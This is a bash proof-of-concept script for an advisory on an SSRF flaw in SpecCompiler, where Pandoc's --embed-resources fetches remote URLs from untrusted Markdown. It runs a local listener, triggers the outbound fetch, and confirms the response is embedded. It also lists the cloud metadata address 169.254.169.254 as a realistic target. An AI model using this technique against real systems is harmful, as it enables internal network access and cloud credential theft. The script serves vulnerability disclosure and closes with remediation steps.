#!/usr/bin/env bash
# =============================================================================
# SpecCompiler — PoC: SSRF via remote resource fetching (--embed-resources)
# CWE-918 (advisory: 14-ssrf-remote-resources)
#
# With html5.embed_resources (--embed-resources), Pandoc fetches every resource
# the document references, including remote URLs from untrusted Markdown -> the
# build makes an outbound request (SSRF) and the response is embedded.
# Use ONLY in an authorized lab.
#
#   SPECCOMPILER_HOME=/path/SpecCompiler VENDOR=$HOME/specc-vendor bash poc.sh
# =============================================================================
set -euo pipefail

: "${SPECCOMPILER_HOME:?export SPECCOMPILER_HOME=<checkout do commit vulnerável>}"
VENDOR="${VENDOR:-$HOME/specc-vendor}"
WORK="${WORK:-$HOME/ssrf-poc}"
PORT="${PORT:-8766}"

export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"

hr(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

command -v python3 >/dev/null 2>&1 || { echo "python3 é necessário (listener local)."; exit 1; }

hr "0. Revisão"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD

hr "1. Serviço interno local (alvo do SSRF) + listener"
rm -rf "$WORK"; mkdir -p "$WORK/listen" "$WORK/proj"
python3 - "$WORK/listen/probe.png" <<'PY'
import base64, sys
png = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")
open(sys.argv[1], "wb").write(png)
PY
( cd "$WORK/listen" && python3 -m http.server "$PORT" >"$WORK/listen.log" 2>&1 ) &
LISTEN_PID=$!
trap 'kill "$LISTEN_PID" 2>/dev/null || true' EXIT
sleep 1
echo "listener em http://127.0.0.1:$PORT (log: $WORK/listen.log)"

hr "2. Projeto com embed_resources + recurso remoto"
cd "$WORK/proj"
cat > project.yaml <<'YAML'
project:
  code: SSRF
  name: SSRF PoC
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
html5:
  standalone: true
  embed_resources: true
YAML
printf '# SSRF PoC\n\n![x](http://127.0.0.1:%s/probe.png)\n' "$PORT" > doc.md
cat project.yaml
echo "--- doc.md ---"; cat doc.md

hr "3. Build -> o build faz a requisição de saída"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null || true
sleep 1
echo "== log do listener (requisição vinda do build) =="
if grep -E "GET /probe" "$WORK/listen.log"; then
  echo ">>> SSRF CONFIRMADO: o build buscou uma URL arbitrária"
else
  echo ">>> nenhuma requisição registrada"
fi

hr "4. Evidência de exfiltração — o conteúdo remoto foi embutido"
if grep -o "data:image/png;base64" build/www/doc.html | head -1; then
  echo ">>> conteúdo remoto EMBUTIDO no documento (data: URI)"
else
  echo ">>> não embutido (o fetch pode ter falhado)"
fi

hr "5. Alvos realistas de SSRF (nota)"
echo "  http://169.254.169.254/latest/meta-data/   # metadata cloud (AWS/GCP)"
echo "  http://127.0.0.1:6379/                     # serviços internos locais"

hr "6. Correção esperada"
echo "  a) não usar --embed-resources com conteúdo não confiável (html5.embed_resources: false)"
echo "  b) allow-list de hosts/esquemas e bloqueio de faixas privadas/link-local/loopback"
echo "  c) PlantUML: restringir !includeurl / executar sem egress"

hr "Done"
echo "Evidência: $WORK/listen.log  e  $WORK/proj/build/www/doc.html"
echo "Cleanup:   rm -rf '$WORK'"
